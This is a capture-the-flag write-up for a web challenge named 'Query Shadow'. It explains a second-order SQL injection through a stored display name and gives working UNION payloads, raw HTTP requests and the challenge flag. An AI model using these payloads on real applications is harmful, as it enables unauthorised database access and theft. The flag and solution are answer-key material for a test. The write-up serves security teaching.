# Query Shadow

## Category

Web / stored SQL injection

## Summary

The application has a second-order SQL injection in its display-name feature.
The profile form stores a display name without treating it as executable input,
but the `/colleagues` page later uses that stored value to construct its staff
lookup. A quote in the saved display name changes the lookup's SQL syntax on a
later request. A two-column union then matches the page's `Username` and
`Display name` output columns and exposes the challenge secret.

## Discovery

1. Visit `/register`, create an account, and follow the redirect to `/profile`.
   The profile form has one interesting controllable field: `nickname` (shown
   to users as **Display name**).
2. The UI description says that `/colleagues` finds users with the same display
   name. That makes the stored value a likely input to a database predicate.
3. Save a harmless quote-based boolean probe as the display name:

   ```text
   ' OR 1=1 -- 
   ```

4. Open `/colleagues`. Instead of showing only one matching display name, the
   result contains every directory record. This confirms that the saved value
   was later interpolated into a SQL `WHERE` clause. It is *second-order*
   because the injection is stored in `/profile` and executed only when the
   separate `/colleagues` route reads it back.

## Exploit

The result table always renders two fields, so the union must also return two
columns. Suppress normal directory rows with an always-false condition, then
return the secret table's key and value:

```sql
' AND 1=0 UNION SELECT name, value FROM secrets-- 
```

This produces the following row on `/colleagues`:

| Username column | Display name column |
| --- | --- |
| `vault_token` | `crest{sec0nd_0rder_1nj3ct10n_sh4d0w}` |

The likely vulnerable query shape is equivalent to:

```sql
SELECT username, nickname
FROM users
WHERE nickname = '<stored display name>';
```

After interpolation, the injected value closes the quoted string, makes the
original lookup false, and appends a compatible two-field result set. The SQL
comment marker discards the final quote and remaining original syntax.

## Reproduce

```bash
python3 solve.py
```

The solver creates or reuses a local challenge account, saves the payload, and
extracts the flag from the Colleagues response. It was syntax-checked and run
against the supplied target.

Raw HTTP sequence:

```http
POST /register
Content-Type: application/x-www-form-urlencoded

username=shadowprobe_1486&password=SafePass_1486
```

```http
POST /profile
Cookie: session=<issued session>
Content-Type: application/x-www-form-urlencoded

nickname=%27%20AND%201%3D0%20UNION%20SELECT%20name%2C%20value%20FROM%20secrets--%20
```

```http
GET /colleagues
Cookie: session=<issued session>
```

Payload:

```sql
' AND 1=0 UNION SELECT name, value FROM secrets-- 
```

## Flag

crest{sec0nd_0rder_1nj3ct10n_sh4d0w}
